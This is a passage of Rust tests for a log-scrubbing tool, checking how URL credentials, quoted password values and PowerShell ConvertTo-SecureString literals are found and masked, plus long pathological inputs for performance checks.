    for (h, colon, at) in reference_userinfo(&chars) {
        if !keep_user {
            out.extend(&chars[copied..h]);
            out.push_str("://");
            out.push_str(mask);
        } else if at > colon + 1 {
            out.extend(&chars[copied..=colon]);
            out.push_str(mask);
        } else {
            out.extend(&chars[copied..at]);
        }
        copied = at;
    }
    out.extend(&chars[copied..]);
    out
}

/// The non-empty URL passwords [`reference_userinfo`] finds, in order.
fn reference_passwords(text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    reference_userinfo(&chars)
        .into_iter()
        .filter(|&(_, colon, at)| at > colon + 1)
        .map(|(_, colon, at)| chars[colon + 1..at].iter().collect())
        .collect()
}

#[test]
fn url_passwords_lists_each_password_in_order() {
    let secret = secret();
    let line = format!("a://u:{secret}@h1 b://v:@h2 c://w:p@ss/x@h3/path d://git@h4");
    assert_eq!(url_passwords(&line), [secret.as_str(), "p@ss/x"]);
}

/// Each URL's userinfo as [`url_userinfos`] reads the grammar, a char at a time: after `://` the
/// authority runs to the first `/`, `?` or `#`, and its userinfo to the last `@` in it.
fn reference_userinfos(chars: &[char]) -> Vec<String> {
    let mut found = Vec::new();
    let mut i = 0;
    while i + 3 <= chars.len() {
        if chars[i..i + 3] != [':', '/', '/'] {
            i += 1;
            continue;
        }
        let start = i + 3;
        let end = (start..chars.len())
            .find(|&k| "/?#".contains(chars[k]))
            .unwrap_or(chars.len());
        if let Some(at) = (start..end).rev().find(|&k| chars[k] == '@') {
            found.push(chars[start..at].iter().collect());
        }
        i = end;
    }
    found
}

/// scalo-py's `_has_userinfo` (`src/scalo/config/managed.py`): the text after the first `://` has
/// an `@` before its first `/`, `?` or `#`.
fn has_userinfo(text: &str) -> bool {
    let Some((_, rest)) = text.split_once("://") else {
        return false;
    };
    let authority = rest.split(['/', '?', '#']).next().unwrap_or(rest);
    authority.contains('@')
}

/// The rows scalo-py's managed config decides on, then rows where a masker, a URL parser and the
/// guard part.
#[test]
fn url_userinfos_lists_a_user_with_or_without_a_password() {
    let rows: [(&str, &[&str]); 23] = [
        ("https://u:p@h/x", &["u:p"]),
        ("https://u@h/x", &["u"]),
        ("postgres://svc@db:5432/app", &["svc"]),
        ("https://h/x?a=b@c", &[]),
        ("https://h/a@b", &[]),
        ("https://h/#u@x", &[]),
        ("u:p@h", &[]),
        ("mailto:u@h", &[]),
        ("ssh://git@host", &["git"]),
        ("https://:p@h", &[":p"]),
        ("https://@h", &[""]),
        ("https://:@h", &[":"]),
        ("https://host:8443/@scope/pkg", &[]),
        ("https://u:p@ss/w@h/x", &["u:p"]),
        (
            "ftp://user@domain.com:pass@ftp.host/",
            &["user@domain.com:pass"],
        ),
        ("a://u@h?next=b://v:w@x/", &["u", "v:w"]),
        ("https://u%40x:p%2F@h", &["u%40x:p%2F"]),
        ("https://\u{fc}:p@h", &["\u{fc}:p"]),
        ("//u@h/", &[]),
        ("https://h?x=a@b", &[]),
        ("https://u @h", &["u "]),
        ("https://user :password@host", &["user :password"]),
        ("", &[]),
    ];
    for (text, want) in rows {
        assert_eq!(url_userinfos(text), want, "{text}");
    }
    // The masker reads a password past `/`, so these two answer differently by design.
    assert_eq!(url_passwords("https://u:p@ss/w@h/x"), ["p@ss/w"]);
    assert_eq!(url_passwords("https://host:8443/@scope/pkg"), ["8443/"]);
    // A user with no password is no password, so the masker and its list leave it as it is.
    assert_eq!(
        url_passwords("ssh://git@host https://u@h/x"),
        Vec::<&str>::new()
    );
    assert_eq!(
        mask_url_userinfo("ssh://git@host", "***", false),
        "ssh://git@host"
    );
}

const ALPHABET: [&str; 16] = [
    "a", "B", "1", ".", ",", ":", ":", "/", "/", "@", "@", "?", "#", " ", "\\", "://",
];

proptest! {
    #![proptest_config(ProptestConfig::with_cases(20_000))]

    #[test]
    fn the_url_masker_reads_random_text_as_the_grammar_does(
        parts in proptest::collection::vec(proptest::sample::select(ALPHABET.to_vec()), 0..24)
    ) {
        let text = parts.concat();
        prop_assert_eq!(mask_url_userinfo(&text, MASK, true), reference_mask(&text, MASK, true));
        prop_assert_eq!(mask_url_userinfo(&text, "***", false), reference_mask(&text, "***", false));
        prop_assert_eq!(url_passwords(&text), reference_passwords(&text));
    }

    #[test]
    fn the_userinfo_list_reads_random_text_as_the_grammar_does(
        parts in proptest::collection::vec(proptest::sample::select(ALPHABET.to_vec()), 0..24)
    ) {
        let text = parts.concat();
        let chars: Vec<char> = text.chars().collect();
        let listed = url_userinfos(&text);
        prop_assert_eq!(&listed, &reference_userinfos(&chars));
        // scalo-py's guard reads the first `://` alone. The list refuses all it does, and the same
        // text where there's one `://`.
        prop_assert!(!has_userinfo(&text) || !listed.is_empty());
        if text.matches("://").count() == 1 {
            prop_assert_eq!(!listed.is_empty(), has_userinfo(&text));
        }
    }
}

/// Every URL userinfo the real corpus holds, the guard's refusals and the default masker's answers
/// on the same lines.
#[test]
fn url_userinfos_read_the_corpus_as_the_grammar_does() {
    use crate::sub::scrub::shared_tests::corpus::for_each_record_of;
    // The URL parser's own cases, `uri`, have a test of their own below.
    let tags = [
        "syslog", "cef", "leef", "kv", "mixed", "access", "text", "csv", "tsv", "json", "ndjson",
        "naughty", "xml", "http", "ua",
    ];
    let (mut records, mut with_scheme, mut urls) = (0_usize, 0_usize, 0_usize);
    let mut listed: Vec<(String, Vec<String>)> = Vec::new();
    for_each_record_of(&tags, |r| {
        records += 1;
        let text = String::from_utf8_lossy(r.bytes);
        if !text.contains("://") {
            assert!(url_userinfos(&text).is_empty(), "{}", r.at());
            return;
        }
        with_scheme += 1;
        urls += text.matches("://").count();
        let chars: Vec<char> = text.chars().collect();
        let found = url_userinfos(&text);
        assert_eq!(found, reference_userinfos(&chars), "{}", r.at());
        assert!(!has_userinfo(&text) || !found.is_empty(), "{}", r.at());
        assert_eq!(
            url_passwords(&text),
            reference_passwords(&text),
            "{}",
            r.at()
        );
        if !found.is_empty() {
            listed.push((r.at(), found.into_iter().map(str::to_owned).collect()));
        }
    });
    println!(
        "{records} records, {with_scheme} with a scheme, {urls} `://`, {} listed",
        listed.len()
    );
    assert!(urls > 500, "{urls} `://` in {records} records");
    // A committed user-agent string carries `mailto://webindexerv1@yahoo.com;`. Free text has no
    // `/` to end the authority, so the span runs on over the space after it. The local tier adds
    // Akka addresses, `akka.tcp://sparkExecutorActorSystem@host`, and an account name as a user.
    let spans: Vec<&String> = listed.iter().flat_map(|(_, found)| found).collect();
    assert!(
        spans
            .iter()
            .any(|u| u.starts_with("webindexerv1@yahoo.com")),
        "{:?}",
        &spans[..spans.len().min(3)]
    );
}

/// web-platform-tests' URL cases, read as scalo-py's guard reads them: the list refuses the same
/// inputs `has_userinfo` does, and the credentials the URL parser reads that neither sees are the
/// extra-slash form.
#[test]
fn url_userinfos_guard_the_url_parser_tests_as_scalo_py_does() {
    let bytes =
        crate::shared_tests::corpus::file_bytes("wpt-url", "url/resources/urltestdata.json");
    let cases: Vec<Value> = serde_json::from_slice(&bytes).expect("parse urltestdata.json");
    let (mut inputs, mut refused) = (0_usize, 0_usize);
    let mut escaped: Vec<String> = Vec::new();
    for case in cases.iter().filter(|c| c.is_object()) {
        let input = case["input"].as_str().expect("input");
        if !input.contains("://") {
            continue;
        }
        let listed = !url_userinfos(input).is_empty();
        assert_eq!(listed, has_userinfo(input), "{input}");
        inputs += 1;
        refused += usize::from(listed);
        let reads = |key: &str| !case[key].as_str().unwrap_or_default().is_empty();
        let credential =
            case["failure"].as_bool() != Some(true) && (reads("username") || reads("password"));
        if credential && !listed {
            escaped.push(input.to_owned());
        }
    }
    println!("{inputs} inputs, {refused} refused, credentials not listed: {escaped:#?}");
    assert_eq!((inputs, refused), (568, 43));
    // The parser skips extra slashes before an authority. Neither a text scan nor the guard does.
    assert_eq!(escaped, ["http:////////user:@google.com:99?foo"]);
}

/// The end of the quoted value opening at `start`, past `\` escapes and a
/// doubled quote inside the value, or `None` when it never closes. A close
/// after `=`, `:`, `,` or `;`, blanks aside, or before a character no value
/// ends at, gives way to the first quote skipped as doubled or ticked, and so do a line
/// break and the end of the text.
fn reference_escaped_end(value: &[char], start: usize, multiline: bool) -> Option<usize> {
    let quote = value[start];
    let mut at = start + 1;
    let mut first = None;
    // Running out after a doubled quote ends the value there,
    // unless what lies between may start a pair or close a container.
    let ran_out = |first: Option<usize>, end: usize| {
        first.map(|first| {
            if value[first..end]
                .iter()
                .any(|c| matches!(c, '=' | ':' | ',' | ';' | '}' | ']'))
            {
                first
            } else {
                end
            }
        })
    };
    while at < value.len() {
        let next = if at + 1 < value.len() {
            value[at + 1]
        } else {
            '\0'
        };
        match value[at] {
            '\\' if at + 1 == value.len() || ((!multiline || first.is_some()) && next == '\n') => {
                return ran_out(first, at + 1);
            }
            '\\' => at += 2,
            '\n' if !multiline || first.is_some() => return ran_out(first, at),
            c if (c == quote && at > start + 1 || c == '`' && quote == '"') && next == quote => {
                if first.is_none() {
                    first = Some(at + if c == quote { 1 } else { 2 });
                }
                at += 2;
            }
            c if c == quote => {
                let mut before = at - 1;
                while before > start && matches!(value[before], ' ' | '\t') {
                    before -= 1;
                }
                let ends = at + 1 == value.len()
                    || reference_ends_value(
                        next,
                        if at + 2 < value.len() {
                            Some(value[at + 2])
                        } else {
                            None
                        },
                    );
                return match first {
                    Some(first)
                        if matches!(value[before], '=' | ':' | ',' | ';')
                            || matches!(value[at - 1], ' ' | '\t')
                            || !ends =>
                    {
                        Some(first)
                    }
                    _ => Some(at + 1),
                };
            }
            _ => at += 1,
        }
    }
    ran_out(first, value.len())
}

/// The end of the quoted value opening at `start` at its next quote, escaped or not.
fn reference_plain_end(value: &[char], start: usize, multiline: bool) -> Option<usize> {
    let close = (start + 1..value.len()).find(|&at| value[at] == value[start])?;
    (multiline || !value[start..close].contains(&'\n')).then_some(close + 1)
}

/// Where a quoted value that closes at no quote runs to: the end of its line, or, when it may cross lines, the end of the text short of a final line break.
fn reference_never_closes(value: &[char], start: usize, multiline: bool) -> usize {
    if multiline {
        value.len() - usize::from(value.last() == Some(&'\n'))
    } else {
        (start..value.len())
            .find(|&at| value[at] == '\n')
            .unwrap_or(value.len())
    }
}

/// `value` with its leading quoted value masked, read one character at a time, as a check on the scanner.
///
/// The value opens at the first character `skip` stops at and closes at its
/// first quote no `\` escapes, else at its next quote, else where
/// [`reference_never_closes`] says. `mask` gives the replacement for an
/// opening quote, given whether a quote closes it, and whether the value may
/// cross a line. `None` when no quote opens the value, or when a doubled quote
/// opens it and text that ends no value follows, or another closes it, which
/// `a_doubled_quote_value_is_masked_to_its_close` covers, or when the value
/// goes on past a quote, which `a_value_that_goes_on_past_a_quote_masks_on` does.
fn reference_quoted(
    value: &str,
    skip: fn(char) -> bool,
    mask: fn(char, bool) -> (String, bool),
) -> Option<String> {
    let chars: Vec<char> = value.chars().collect();
    let start = chars.iter().take_while(|&&c| skip(c)).count();
    let quote = *chars.get(start).filter(|c| matches!(c, '"' | '\''))?;
    if quote == '"' && chars.get(start + 1) == Some(&'"') {
        let rest = &chars[start + 2..];
        let runs_on = rest
            .first()
            .is_some_and(|c| !c.is_whitespace() && !matches!(c, ',' | '"' | '\''));
        if runs_on || rest.windows(2).any(|pair| pair == ['"', '"']) {
            return None;
        }
    }
    let (_, multiline) = mask(quote, true);
    let closed = reference_escaped_end(&chars, start, multiline)
        .or_else(|| reference_plain_end(&chars, start, multiline));
    let end = closed.unwrap_or_else(|| reference_never_closes(&chars, start, multiline));
    let marks = |c: &&char| matches!(c, '"' | '\'' | '`' | '\\');
    let after = end + chars[end..].iter().take_while(marks).count();
    if chars
        .get(after)
        .is_some_and(|c| c.is_alphanumeric() || "$_@".contains(*c))
        && matches!(chars[after - 1], '"' | '\'' | '`')
    {
        return None;
    }
    let (masked, _) = mask(quote, closed.is_some());
    Some(String::from_iter(&chars[..start]) + &masked + &String::from_iter(&chars[end..]))
}

/// `password=<value>` with a quoted value masked inside its quotes when one
/// closes it, else whole, never past a line break.
fn reference_equals(value: &str) -> Option<String> {
    let masked = reference_quoted(
        value,
        |c| matches!(c, ' ' | '\t'),
        |quote, closed| {
            let masked = if closed {
                format!("{quote}{MASK}{quote}")
            } else {
                MASK.to_string()
            };
            (masked, false)
        },
    )?;
    Some(format!("password={masked}"))
}

/// `{"password": <value>` with a double-quoted value masked inside its quotes
/// across lines, and a single-quoted one inside its quotes when one closes it
/// on its line, else whole within its line.
fn reference_colon(value: &str) -> Option<String> {
    let masked = reference_quoted(value, char::is_whitespace, |quote, closed| {
        if quote == '"' {
            (format!("\"{MASK}\""), true)
        } else if closed {
            (format!("'{MASK}'"), false)
        } else {
            (MASK.to_string(), false)
        }
    })?;
    Some(format!("{{\"password\": {masked}"))
}

const QUOTED_ALPHABET: [&str; 13] = [
    "a", "b", " ", "\n", "\"", "\"", "'", "'", "\\", "\\", "`", "=", ",",
];

proptest! {
    #![proptest_config(ProptestConfig::with_cases(10_000))]

    #[test]
    fn a_quoted_value_is_read_as_a_scanner_reads_it(
        parts in proptest::collection::vec(proptest::sample::select(QUOTED_ALPHABET.to_vec()), 0..16)
    ) {
        let value = parts.concat();
        if let Some(expected) = reference_equals(&value) {
            prop_assert_eq!(masked(&format!("password={value}")), expected);
        }
        if let Some(expected) = reference_colon(&value) {
            prop_assert_eq!(masked(&format!("{{\"password\": {value}")), expected);
        }
    }
}

/// A doubled quote, then a quote after a blank: the blank sets the last quote
/// apart as the next argument's opener, so the value closes at the first.
#[test]
fn a_quote_after_a_blank_opens_rather_than_closes_a_doubled_value() {
    let text = r#"password="a"" ""#;
    assert_eq!(masked(text), format!(r#"password="{MASK}"" ""#));
    assert_eq!(reference_equals(r#""a"" ""#), Some(masked(text)));
}

/// Each word `ConvertTo-SecureString` takes as plain text is masked through
/// its quotes, to the end of the line where its end is unclear, and a
/// parameter's name, a variable and the next command are left.
#[test]
fn a_secure_string_literal_is_masked_whole_through_its_quotes() {
    for (text, want) in [
        (
            "ConvertTo-SecureString 'hun;ter|2 x' -AsPlainText -Force; Get-Date",
            "ConvertTo-SecureString [REDACTED] -AsPlainText -Force; Get-Date",
        ),
        (
            "ConvertTo-SecureString -String \"hun;ter|2 x\" -AsPlainText",
            "ConvertTo-SecureString -String [REDACTED] -AsPlainText",
        ),
        (
            "convertto-securestring -String:hunter2 -AsPlainText -Force",
            "convertto-securestring -String:[REDACTED] -AsPlainText -Force",
        ),
        (
            "ConvertTo-SecureString \u{2013}String \u{201c}hunter 2\u{201d} \u{2013}Force",
            "ConvertTo-SecureString \u{2013}String [REDACTED] \u{2013}Force",
        ),
        (
            r#"{"m":"ConvertTo-SecureString \"hunter 2\" -Force","k":1}"#,
            r#"{"m":"ConvertTo-SecureString [REDACTED] -Force","k":1}"#,
        ),
        // Pieces joined by `+` are words of their own.
        (
            "ConvertTo-SecureString 'hun' + 'ter 2' -Force",
            "ConvertTo-SecureString [REDACTED] [REDACTED] [REDACTED] -Force",
        ),
        // Where the plain text ends is unclear.
        (
            "ConvertTo-SecureString \"a`\" b\" -AsPlainText\nGet-Date",
            "ConvertTo-SecureString [REDACTED]\nGet-Date",
        ),
        (
            "ConvertTo-SecureString $(\"hun\" + \"ter2\") -Force\nGet-Date",
            "ConvertTo-SecureString [REDACTED]\nGet-Date",
        ),
        (
            "ConvertTo-SecureString 'don''t' -Force",
            "ConvertTo-SecureString [REDACTED] -Force",
        ),
        // A variable holds no literal.
        (
            "ConvertTo-SecureString ${my pw} -AsPlainText",
            "ConvertTo-SecureString ${my pw} -AsPlainText",
        ),
        (
            "(ConvertTo-SecureString $env:PW -AsPlainText -Force)",
            "(ConvertTo-SecureString $env:PW -AsPlainText -Force)",
        ),
        (
            "(Get-Content $credFile | ConvertTo-SecureString)",
            "(Get-Content $credFile | ConvertTo-SecureString)",
        ),
        // A list of key bytes isn't the plain text, and what follows it may be.
        (
            "cat s.txt | ConvertTo-SecureString -Key (1..16)",
            "cat s.txt | ConvertTo-SecureString -Key (1..16)",
        ),
        (
            "ConvertTo-SecureString -Key (3, 4) -String 'hunter2'",
            "ConvertTo-SecureString -Key (3, 4) -String [REDACTED]",
        ),
        // A backtick before a line break continues the command.
        (
            "ConvertTo-SecureString `\n  -AsPlainText `\r\n  -String 'hunter2'",
            "ConvertTo-SecureString `\n  -AsPlainText `\r\n  -String [REDACTED]",
        ),
        (
            "ConvertTo-SecureString 'x' -AsPlainText -Force",
            "ConvertTo-SecureString [REDACTED] -AsPlainText -Force",
        ),
        (
            "ConvertTo-SecureString -String \"x\" -AsPlainText",
            "ConvertTo-SecureString -String [REDACTED] -AsPlainText",
        ),
        (
            r#"ConvertTo-SecureString "a""b" -AsPlainText"#,
            "ConvertTo-SecureString [REDACTED] -AsPlainText",
        ),
        (
            r#"{"m":"ConvertTo-SecureString 'x' -AsPlainText -Force","k":1}"#,
            r#"{"m":"ConvertTo-SecureString [REDACTED] -AsPlainText -Force","k":1}"#,
        ),
        (
            r#"{"m":"ConvertTo-SecureString -String \"x\" -AsPlainText","k":1}"#,
            r#"{"m":"ConvertTo-SecureString -String [REDACTED] -AsPlainText","k":1}"#,
        ),
        (
            r#"{"m":"ConvertTo-SecureString \"a\"\"b\" -AsPlainText","k":1}"#,
            r#"{"m":"ConvertTo-SecureString [REDACTED] -AsPlainText","k":1}"#,
        ),
        // Quotes that touch are one word.
        (
            r#"ConvertTo-SecureString",""," -Force
Get-Date"#,
            "ConvertTo-SecureString[REDACTED]\nGet-Date",
        ),
        (
            r#"{"m":"ConvertTo-SecureString \"a\"\",\" -Force","k":1}"#,
            r#"{"m":"ConvertTo-SecureString [REDACTED]","k":1}"#,
        ),
        // A value that ran past the close of an inner string keeps its end.
        (
            r#"{"m":"\"ConvertTo-SecureString 'a\"b'' 'hunter2","k":1}"#,
            r#"{"m":"\"ConvertTo-SecureString [REDACTED][REDACTED]","k":1}"#,
        ),
        // A bare word before a quote is a value of its own.
        (
            r#"{"m":"\"ConvertTo-SecureString hunter2'; \"hunter3'","k":1}"#,
            r#"{"m":"\"ConvertTo-SecureString [REDACTED][REDACTED]","k":1}"#,
        ),
        (
            r"ConvertTo-SecureString ('a'+'b'); ConvertTo-SecureString `
  'hunter2' -AsPlainText",
            r"ConvertTo-SecureString [REDACTED]`
  [REDACTED] -AsPlainText",
        ),
        // A here-string runs to the line its closing quote starts.
        (
            "ConvertTo-SecureString @\"\nhunter2\n \"@ (x`\n\"@ -AsPlainText\nGet-Date",
            "ConvertTo-SecureString [REDACTED]\n\"@ -AsPlainText\nGet-Date",
        ),
        (
            "# 5\" disk\nConvertTo-SecureString -String @' \t\r\na\"b\r\n'@ -Force\r\nGet-Date",
            "# 5\" disk\nConvertTo-SecureString -String [REDACTED]\n'@ -Force\r\nGet-Date",
        ),
        (
            "\"ConvertTo-SecureString @\"\nhunter2\n\"@ -AsPlainText\" ok",
            "\"ConvertTo-SecureString [REDACTED]\n\"@ -AsPlainText\" ok",
        ),
        (
            "ConvertTo-SecureString @'\nhunter2\n\"@ -AsPlainText\nhunter3",
            "ConvertTo-SecureString [REDACTED]",
        ),
        // With no value before the string's close there's nothing to mask.
        (
            r#"{"m":"say \"ConvertTo-SecureString \" x"}"#,
            r#"{"m":"say \"ConvertTo-SecureString \" x"}"#,
        ),
    ] {
        assert_eq!(masked(text), want, "{text}");
    }
}

#[test]
fn a_quote_like_its_strings_own_masks_past_the_unclear_end() {
    for (text, expected) in [
        (
            "powershell -c 'ConvertTo-SecureString ''hunter2'' -AsPlainText'; Get-Date",
            "powershell -c 'ConvertTo-SecureString [REDACTED]",
        ),
        (
            r#"powershell -c "ConvertTo-SecureString -String ""hunter2"" -AsPlainText" ok"#,
            r#"powershell -c "ConvertTo-SecureString -String [REDACTED]"#,
        ),
        (
            r#"powershell -c "ConvertTo-SecureString "hunter2" -AsPlainText" ok
Get-Date"#,
            r#"powershell -c "ConvertTo-SecureString [REDACTED]
Get-Date"#,
        ),
        (
            r#"powershell -c "ConvertTo-SecureString("hunter2") -Force" ok"#,
            r#"powershell -c "ConvertTo-SecureString[REDACTED]"#,
        ),
        (
            r"sh -c 'ConvertTo-SecureString '\''hunter2'\'' -Force' ok",
            "sh -c 'ConvertTo-SecureString [REDACTED]",
        ),
        (
            r#"sh -c 'ConvertTo-SecureString '"'"'hunter2'"'"' -Force' ok"#,
            "sh -c 'ConvertTo-SecureString [REDACTED]",
        ),
        (
            r#"{"m":"cmd /c \"ConvertTo-SecureString \"\"hunter2\"\" -Force\" ok"}"#,
            r#"{"m":"cmd /c \"ConvertTo-SecureString [REDACTED]"}"#,
        ),
        (
            r#"{"m":"cmd /c \"ConvertTo-SecureString \"hunter2\" -Force\" ok"}"#,
            r#"{"m":"cmd /c \"ConvertTo-SecureString [REDACTED]"}"#,
        ),
        (
            r#"{"m":"cmd /c \"ConvertTo-SecureString @\"\nhunter2\n\"@ -Force\""}"#,
            r#"{"m":"cmd /c \"ConvertTo-SecureString [REDACTED]"}"#,
        ),
        (
            "pwsh -c 'ConvertTo-SecureString ''a'''; ConvertTo-SecureString `\n  'b' -AsPlainText",
            "pwsh -c 'ConvertTo-SecureString [REDACTED]`\n  [REDACTED] -AsPlainText",
        ),
        (
            r#""\"ConvertTo-SecureString \"a"b"#,
            r#""\"ConvertTo-SecureString [REDACTED]"b"#,
        ),
        // Any other quote ends the string as before.
        (
            r#""ConvertTo-SecureString 'hunter2' -Force" and more"#,
            r#""ConvertTo-SecureString [REDACTED] -Force" and more"#,
        ),
        (
            r#"{"m":"ran \"ConvertTo-SecureString 'abc\" hunter2' -Force\" ok"}"#,
            r#"{"m":"ran \"ConvertTo-SecureString [REDACTED] -Force\" [REDACTED]"}"#,
        ),
        (
            "ConvertTo-SecureString a ; pwsh -c 'ConvertTo-SecureString b' ok",
            "ConvertTo-SecureString [REDACTED] ; pwsh -c 'ConvertTo-SecureString [REDACTED]' ok",
        ),
        (
            "ConvertTo-SecureString hunter2 ; sh -c 'ConvertTo-SecureString (a)' ok",
            "ConvertTo-SecureString [REDACTED] ; sh -c 'ConvertTo-SecureString [REDACTED]' ok",
        ),
        (
            r#"{"m":"ConvertTo-SecureString @","k":1}"#,
            r#"{"m":"ConvertTo-SecureString [REDACTED]","k":1}"#,
        ),
        (
            "sh -c 'ConvertTo-SecureString (a); echo it's' ok",
            "sh -c 'ConvertTo-SecureString [REDACTED]",
        ),
    ] {
        assert_eq!(masked(text), expected, "{text}");
    }
}

/// Lines a scan that restarts past each match reads in quadratic time, each
/// `k` times the base length.
fn long_lines(k: usize) -> Vec<String> {
    let mut lines = vec![
        "A".repeat(100_000 * k) + " a://x",
        "a://:".to_string() + &"A".repeat(100_000 * k),
        "1a".repeat(50_000 * k) + " b://x",
        "a://:".to_string() + &"@".repeat(100_000 * k),
        "a://:".to_string() + &"@a".repeat(50_000 * k),
        "a://:@".to_string() + &"a".repeat(100_000 * k) + "@",
        "://a:".repeat(25_000 * k),
        "://".to_string() + &"a".repeat(100_000 * k),
        "password: f(".repeat(10_000 * k),
        "password: \"".repeat(10_000 * k),
        "token=".repeat(20_000 * k),
        "bearer ".repeat(15_000 * k),
        "Bearer \"x\" Bearer \"\"\"x\"\"\" ".repeat(5_000 * k),
        "password:\n- x\n".to_string() + &" \x0b\n".repeat(30_000 * k),
        "password:\n- x\n".to_string() + &" \u{a0}\n".repeat(30_000 * k),
        "bearer.".repeat(15_000 * k),
        format!("msg=\"password={}\"", "n".repeat(100_000 * k)),
        format!("msg=\"password=x{}\"", "\\\\".repeat(50_000 * k)),
        format!("msg=\"password: x{}\"", "\\\\".repeat(50_000 * k)),
        "Bearer\x1b[0m ".repeat(10_000 * k),
        "x=\x1b[".repeat(20_000 * k),
        "password=[x] ".repeat(5_000 * k) + &" ".repeat(50_000 * k),
        "secret:".to_string() + &"\n".repeat(100_000 * k),
        "token=\\u001b[1".repeat(10_000 * k),
        "X-Upstream: \x1b[1mBasic ".repeat(5_000 * k),
        "msg=\"PWD=\" PWD=/a ".repeat(5_000 * k),
        "password: \"".to_string() + &"\\".repeat(100_000 * k),
        "password: \"".to_string() + &"\\\"".repeat(50_000 * k),
        "password=\"".to_string() + &"\\\"".repeat(50_000 * k),
        "password: '".to_string() + &"\\'".repeat(50_000 * k),
        "{\"password\": \"".to_string() + &"\\\\".repeat(50_000 * k) + "\"}",
        "password: \"".to_string() + &"password: \\\"".repeat(8_000 * k),
        "password=\"\\\" ".repeat(7_500 * k),
        "\"\\".repeat(50_000 * k),
        "password: 'a ".repeat(10_000 * k),
        "password='a\n".repeat(10_000 * k),
        "password: \"a \n".repeat(10_000 * k),
        "token=Some(\"\\\" ".repeat(7_500 * k),
        "token=1(\n".repeat(12_500 * k),
        "pin: f(\\' x) ".repeat(8_000 * k),
        "token=".to_string() + &"a(".repeat(50_000 * k),
        "token=Some(".to_string() + &"(".repeat(100_000 * k),
        "authorization: a \"".repeat(15_000 * k),
        "authorization: a ".to_string() + &"b, ".repeat(35_000 * k),
        "authorization: a b=\"".to_string() + &"x".repeat(100_000 * k),
        "authorization=a b=\"\n".repeat(12_500 * k),
        "authorization: a b=\"\\\" ".repeat(7_500 * k),
        "token: basic ".repeat(15_000 * k),
        "x-api-key: Token ".to_string() + &"b, ".repeat(35_000 * k),
        "password::".repeat(20_000 * k),
        "authorization: a ".to_string() + &"b&".repeat(50_000 * k),
        "?sig=a".repeat(20_000 * k),
        "&si".repeat(35_000 * k),
        "password=\u{201c}a ".repeat(15_000 * k),
        "password: \u{201e}a ".repeat(15_000 * k),
        "TTY=x ; PWD=a ".repeat(15_000 * k),
        "u : x:y ; PWD=a ".repeat(10_000 * k),
        "sudo: u : PWD=a ; USER=r ; GROUP=g ; ".repeat(5_000 * k),
        "sudo: u : HOST=h ; TTY=t ; CHROOT=c ; PWD=a ; USER=r ; ".repeat(3_000 * k),
        " sudo: u : PWD=a".repeat(7_000 * k),
        " sudo: u : PWD=a ; USER=r".repeat(5_000 * k),
        "TTY=x ; PWD=/a".repeat(8_000 * k),
        "TTY=x ; PWD=/a ; USER=r".repeat(5_000 * k),
        "TTY=x ; PWD=/a b".repeat(8_000 * k),
        "sudo[1]: u : x ; PWD=a ; USER=r ; ENV=e ; ".repeat(5_000 * k),
        "value=/user:name=".repeat(3_000 * k),
        "\u{201c}value=/user:name=".repeat(3_000 * k),
        "&Authorization: ".repeat(3_000 * k),
        "ConvertTo-SecureString ${".repeat(3_000 * k),
        "ConvertTo-SecureString".to_string() + &"\",\"".repeat(30_000 * k),
        "ConvertTo-SecureString".to_string() + &"','".repeat(30_000 * k),
        "ConvertTo-SecureString -String ".to_string() + &"\",\"".repeat(30_000 * k),
        "ConvertTo-SecureString -String ".to_string() + &"','".repeat(30_000 * k),
        "{\"m\":\"ConvertTo-SecureString ".to_string() + &"\\\",\\\"".repeat(20_000 * k) + "\"}",
        "ConvertTo-SecureString \"a ".repeat(4_000 * k),
        "ConvertTo-SecureString 'a'' ".repeat(4_000 * k),
        "ConvertTo-SecureString @\"\n".repeat(4_000 * k),
        "ConvertTo-SecureString @'\n\"@ ".repeat(4_000 * k),
        "ConvertTo-SecureString @\"\n\"@\n".repeat(4_000 * k),
        "\"ConvertTo-SecureString @'\n\" ".repeat(4_000 * k),
        "ConvertTo-SecureString \",\"\",".repeat(4_000 * k),
        "--password \"a\"\" ".repeat(5_000 * k),
        "--password=\",\"\",".repeat(5_000 * k),
        " ".repeat(50_000 * k) + &"invalid header value ".repeat(5_000 * k),
        "invalid header value \"a ".repeat(5_000 * k),
        "invalid header value \\\"a\"b ".repeat(5_000 * k),
        "invalid header value '".to_string() + &"a'".repeat(50_000 * k),
        "{\"m\":\"".to_string() + &"invalid header value 'a\\\\' ".repeat(5_000 * k) + "\"}",
    ];
    // Quotes with no close, each escaped.
    for head in [
        "ConvertTo-SecureString ",
        "ConvertTo-SecureString -String ",
        "--password ",
        "password=",
    ] {
        for unit in ["\\' ", "\\\" "] {
            let text = head.to_owned() + &unit.repeat(20_000 * k);
            lines.extend([format!("{{\"m\":\"{text}\"}}"), text]);
        }
    }
    // Lists of short strings, each ending what is read in it.
    for item in [
        r#""\"ConvertTo-SecureString \"x\"\"","#,
        r#""ConvertTo-SecureString -Key (","#,
        r#""Cookie: sid=\\\"x\\\"","#,
        r#""\"Cookie:a=\"","#,
        r#""\"password=\"x\"\"","#,
        r#""\"--password \"x\"\"","#,
        r#""password=b"x"","#,
        "secret:(\n",
    ] {
        lines.push(format!("[{}1]", item.repeat(4_000 * k)));
    }
    // Commands, keys and cookies in quotes like their own.
    for unit in [
        r#"powershell -c "ConvertTo-SecureString ""a"" -Force" "#,
        r"sh -c 'ConvertTo-SecureString ''a'' -Force' ",
        r#"cmd /c "ConvertTo-SecureString "a" "#,
        r#"ConvertTo-SecureString '"'"'a "#,
        r#"cmd /c \"ConvertTo-SecureString \"a\" "#,
        r#"\"\"password\"\": \"\"a "#,
        r#"Cookie: sid=b\"a "#,
        r"sh -c '--password 'a'' ",
        r#""--authorization x --verbose"y "#,
        r#"cmd /c "password="a"" "#,
        r#"""password"": a "#,
        r#"password=b"a "#,
        "ConvertTo-SecureString (a `\n",
    ] {
        let text = unit.repeat(4_000 * k);
        lines.extend([format!("{{\"m\":\"{text}\"}}"), format!("\"{text}"), text]);
    }
    // Brackets that don't close, each read to its limit.
    let opened = [
        " (\\\"", "( \\\"", "( ", "(\\\" ", "( =", " ( ", "(, ", "(= ", "( ,", "( (", "(( ", "(; ",
        "( `", "( a", "( ;", "a( ", "(  ", "(` ", "(a ",
    ];
    let key = "\"password\":";
    lines.extend(opened.map(|open| key.to_owned() + &format!("{open}{key}").repeat(4_000 * k)));
    lines.push("password: ".to_owned() + &"(`\"password: ".repeat(4_000 * k));
    // Values that each read the same start of a line, blank lines, blanks or tag.
    let block = "password: | # ".repeat(5_000 * k);
